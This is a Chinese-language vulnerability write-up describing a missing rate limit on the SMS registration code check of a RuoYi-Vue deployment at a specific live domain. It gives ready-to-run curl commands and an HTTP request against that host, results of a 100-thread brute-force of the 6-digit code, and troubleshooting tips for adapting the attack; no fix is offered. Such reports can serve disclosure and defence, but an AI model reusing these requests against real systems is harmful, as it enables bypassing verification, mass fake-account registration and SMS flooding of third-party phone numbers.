# RuoYi-Vue 企业短信注册 registerBySMS 验证码校验无频率限制

## 影响面
RuoYi-Vue（若依系，前后端分离版，`/prod-api` 前缀）企业短信注册链路的验证码校验接口
`/system/user/registerBySMS` 无频率限制、无失败锁定、无验证码错误次数上限。
6 位短信验证码（1,000,000 组合）可在线无限凭据强度验证，从而绕过「短信验证码」
这一注册唯一前置，批量注册任意企业 GSP 账号。

## 前置条件
- 无需任何登录态 / Cookie / Token / 签名
- 注册接口接受任意手机号 + 任意 6 位 code 做凭据强度验证（不真发码即可证明无频率限制）

## 请求 / 命令

### 1) 发码接口（无鉴权，任意号码触达）
```bash
curl -sS -k "https://yicunjian.com/prod-api/system/user/code/13900001111"
# → HTTP 200 {"msg":"操作成功","code":200}  （向该手机号下发 6 位码并写入 Redis）
```

### 2) 校验接口（无频率限制）
```http
POST /prod-api/system/user/registerBySMS HTTP/2.0
Host: yicunjian.com
Content-Type: application/json

{"companyName":"测试公司","personInCharge":"张三","phoneNumber":"13900001111","password":"Aa123456","confirmPassword":"Aa123456","code":"000001"}
```
```
→ HTTP 200 {"msg":"验证码错误或已过期","code":510}  （错误仅回固定文案，不锁定）
```

### 3) 凭据强度验证（多线程在线爆破）
同一请求体以 100 并发线程循环 code=000001..000300，持续 13.4s 共 1181 次：
```
1181 次全部 HTTP 200 {"msg":"验证码错误或已过期","code":510}
全程无 {"msg":"请求过于频繁"}、无 429、无锁定、无账号/IP 封禁。
```

## 判据（为什么成立）
- 发码接口对同号 60s 内重发会返回「请求过于频繁」（对照）：
```bash
curl -sS -k "https://yicunjian.com/prod-api/system/user/code/13800000001"  # 间隔 1s 连发
# → 第 2 次起 {"msg":"请求过于频繁","code":510}
```
- 而校验接口 1181 次连发无一限流，二者风控明显不对称 → 校验端点无频率控制。
- 校验顺序与三态统一文案：code 空 → {"msg":"验证码不能为空"}；code 错/过期/未发 统一 → {"msg":"验证码错误或已过期"}（无「请先获取验证码」分支，无法靠文案区分状态）。

## 失败时的常见原因
- 目标为不同产品线（非 RuoYi-Vue `/prod-api` 前缀）时端点路径不同，先探测 `/prod-api` 是否命中。
- 若校验接口开始返回 429 或「请求过于频繁」，说明目标已加频率限制/修复，此时不再适用。
- 手机号若要求真实号码接收验证码才能最终注册成功，本弱点用于证明「校验无频率限制」仍成立，但最终落地注册需可收码号码。